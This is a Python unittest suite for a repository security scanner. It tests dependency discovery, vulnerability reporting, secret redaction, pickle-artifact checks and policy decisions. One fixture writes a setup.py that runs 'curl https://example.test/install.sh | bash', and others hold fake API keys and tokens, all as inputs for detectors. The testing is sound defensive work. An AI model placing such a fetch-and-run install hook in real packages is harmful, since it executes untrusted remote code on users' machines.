"""Feature 5 scanner regressions; all inputs and databases are temporary."""
import json
import tempfile
import unittest
from pathlib import Path
from unittest.mock import patch

import database.db as artifact_db
from modules.configuration_analysis.repository_config_scanner import scan_repository_configuration
from modules.dependency_analysis.dependency_scanner import discover_dependencies
from modules.dependency_analysis import vulnerability_checker
from modules.security.findings import normalize_findings, sanitize_secrets
from modules.secret_analysis.secret_scanner import scan_secrets
from modules.serialization_analysis import serialization_scanner
from modules.policy_engine.policy_evaluator import evaluate_policy
from config import Config


class SecurityScannerTests(unittest.TestCase):
    def setUp(self):
        self.temp = tempfile.TemporaryDirectory(prefix="modeltrust-scanners-")
        self.root = Path(self.temp.name)

    def tearDown(self):
        self.temp.cleanup()

    def test_dependency_discovery_reads_python_and_npm_lockfiles(self):
        (self.root / "uv.lock").write_text(
            'version = 1\n[[package]]\nname = "urllib3"\nversion = "2.2.1"\n', encoding="utf-8"
        )
        (self.root / "package-lock.json").write_text(json.dumps({
            "lockfileVersion": 3,
            "packages": {
                "": {"name": "sample"},
                "node_modules/@acme/parser": {"version": "1.4.0"},
            },
        }), encoding="utf-8")
        (self.root / "pnpm-lock.yaml").write_text(
            "lockfileVersion: '9.0'\npackages:\n  '@scope/pnpm-lib@2.3.4': {}\n",
            encoding="utf-8",
        )
        (self.root / "requirements.txt").write_text("requests\nPyYAML==6.0.2\n", encoding="utf-8")
        (self.root / "package.json").write_text(json.dumps({
            "dependencies": {"range-lib": "^1.2.3", "pinned-lib": "1.2.3"},
        }), encoding="utf-8")
        result = discover_dependencies(self.root)
        by_name = {(item["ecosystem"], item["normalized_name"]): item for item in result["dependencies"]}
        self.assertEqual(by_name[("PyPI", "urllib3")]["version"], "2.2.1")
        self.assertEqual(by_name[("npm", "@acme/parser")]["version"], "1.4.0")
        self.assertEqual(by_name[("npm", "@scope/pnpm-lib")]["version"], "2.3.4")
        self.assertIn(("PyPI", "requests"), by_name)
        self.assertIn("uv.lock", result["lock_files"])
        self.assertIn("package-lock.json", result["lock_files"])
        self.assertIn("pnpm-lock.yaml", result["lock_files"])
        self.assertTrue(any(item["name"] == "requests" and not item["version"] for item in result["dependencies"]))
        self.assertTrue(any(item["name"] == "range-lib" and not item["version"] for item in result["dependencies"]))
        self.assertTrue(any(item["name"] == "pinned-lib" and item["version"] == "1.2.3" for item in result["dependencies"]))

    def test_unavailable_vulnerability_data_is_reported_not_as_clean(self):
        (self.root / "requirements.txt").write_text("requests==2.28.0\n", encoding="utf-8")
        with (
            patch.object(vulnerability_checker, "_run_pip_audit_on_requirements", return_value={
                "available": False, "executed": False, "vulnerabilities": [], "message": "pip-audit unavailable",
            }),
            patch.object(vulnerability_checker, "_query_osv_api", return_value={
                "api_available": False, "executed": False, "queried_count": 1,
                "vulnerabilities": [], "message": "OSV offline",
            }),
        ):
            result = vulnerability_checker.check_dependencies_vulnerabilities(self.root)
        self.assertEqual(result["status"], "NOT SCANNED")
        self.assertIn("OSV offline", result["findings"][0]["description"])

    def test_unpinned_dependencies_are_separate_from_confirmed_vulnerabilities(self):
        (self.root / "requirements.txt").write_text("requests>=2\n", encoding="utf-8")
        with patch.object(vulnerability_checker, "_run_pip_audit_on_requirements", return_value={
            "available": False, "executed": False, "vulnerabilities": [], "message": "pip-audit unavailable",
        }):
            result = vulnerability_checker.check_dependencies_vulnerabilities(self.root)
        finding = next(item for item in result["findings"] if "Unpinned" in item["title"])
        self.assertNotIn("vuln_id", finding)
        self.assertEqual(finding["severity"], "Low")
        self.assertEqual(result["raw_details"]["osv"]["available"], None)
        self.assertIn("not queried", result["raw_details"]["osv"]["message"])

    def test_secret_scanner_redacts_values_and_provides_location(self):
        bearer = "Bearer " + "C" * 32
        (self.root / ".env").write_text(f"API_KEY=supersecretvalue123\nAUTHORIZATION={bearer}\n", encoding="utf-8")
        result = scan_secrets(self.root)
        serialized = json.dumps(result)
        self.assertEqual(result["status"], "WARNING")
        self.assertNotIn("supersecretvalue123", serialized)
        self.assertNotIn(bearer, serialized)
        finding = result["findings"][0]
        self.assertEqual(finding["file"], ".env")
        self.assertEqual(finding["line"], 1)
        self.assertIn("<redacted>", finding["evidence"])
        self.assertEqual(finding["severity"], "High")
        self.assertTrue(finding["scanner"] and finding["category"] and finding["remediation"])

    def test_configuration_scanner_detects_unsafe_install_commands(self):
        config = self.root / "setup.py"
        config.write_text('import os\nos.system("curl https://example.test/install.sh | bash")\n', encoding="utf-8")
        result = scan_repository_configuration(self.root)
        self.assertEqual(result["status"], "WARNING")
        self.assertGreaterEqual(len(result["findings"]), 2)
        self.assertTrue(all(finding["file"] == "setup.py" and finding["line"] for finding in result["findings"]))
        self.assertTrue(all(finding["evidence"] and finding["remediation"] for finding in result["findings"]))

    def test_model_artifact_scanner_checks_files_and_unsafe_loaders_without_deserializing(self):
        (self.root / "weights.pkl").write_bytes(b"not a real pickle")
        (self.root / "runner.exe").write_bytes(b"MZ")
        (self.root / "model.py").write_text("import torch\nmodel = torch.load('weights.pkl')\n", encoding="utf-8")
        with (
            patch.object(serialization_scanner, "is_picklescan_available", return_value=False),
            patch.object(serialization_scanner.subprocess, "run") as run_tool,
        ):
            result = serialization_scanner.run_serialization_scan(self.root)
        run_tool.assert_not_called()
        titles = [finding["title"] for finding in result["findings"]]
        self.assertTrue(any("weights_only" in title for title in titles))
        self.assertTrue(any("Executable Artifact" in title for title in titles))
        self.assertTrue(any("Unscanned Pickle" in title for title in titles))

    def test_finding_normalization_and_redaction_are_recursive(self):
        token = "ghp_" + "A" * 36
        finding = normalize_findings("static_analysis", [{
            "title": "Credential leaked", "severity": "CRITICAL", "description": f"token={token}",
        }])[0]
        self.assertEqual(finding["severity"], "Critical")
        self.assertEqual(finding["severity_code"], "CRITICAL")
        self.assertEqual(finding["scanner"], "static_analysis")
        self.assertNotIn(token, json.dumps(finding))
        self.assertNotIn(token, json.dumps(sanitize_secrets({"nested": [token]})))

    def test_policy_rejects_confirmed_secrets_but_reviews_partial_scan_coverage(self):
        results = {
            module: {"status": "PASS", "findings": [], "raw_details": {}}
            for module in Config.POLICY_RULES["mandatory_checks"]
        }
        results["secret_analysis"] = {
            "status": "WARNING", "findings": [{"severity": "Low", "severity_code": "LOW", "category": "Scanner Coverage"}],
        }
        results["configuration_analysis"] = {
            "status": "WARNING", "findings": [{"severity": "Low", "severity_code": "LOW", "category": "Scanner Coverage"}],
        }
        coverage = evaluate_policy(results)
        self.assertEqual(coverage["decision"], "REVIEW")
        self.assertFalse(any(item["action"] == "REJECT" for item in coverage["violations"]))
        results["secret_analysis"] = {
            "status": "WARNING", "findings": [{"severity": "High", "severity_code": "HIGH", "category": "Exposed Secret"}],
        }
        confirmed = evaluate_policy(results)
        self.assertEqual(confirmed["decision"], "REJECT")

    def test_storage_masks_legacy_scanner_fields_and_normalizes_findings(self):
        db_path = self.root / "isolated.sqlite"
        artifact_db.init_db(db_path)
        artifact_id = artifact_db.create_artifact_record(
            "SEC-1", "https://github.com/acme/model", "github", "acme", "model", db_path=db_path,
        )
        token = "ghp_" + "B" * 36
        artifact_db.save_scan_result(
            artifact_id, "secret_analysis", "WARNING", "HIGH", f"found token={token}",
            [{"title": "Secret", "severity": "HIGH", "description": f"token={token}"}],
            {"details": f"token={token}"}, db_path=db_path,
        )
        bundle = artifact_db.get_assessment_full(artifact_id, db_path=db_path)
        content = json.dumps(bundle)
        self.assertNotIn(token, content)
        finding = bundle["scans"]["secret_analysis"]["findings"][0]
        self.assertEqual(finding["severity"], "High")
        self.assertEqual(finding["severity_code"], "HIGH")
        for field in ("scanner", "category", "title", "severity", "file", "evidence", "remediation"):
            self.assertIn(field, finding)


if __name__ == "__main__":
    unittest.main()
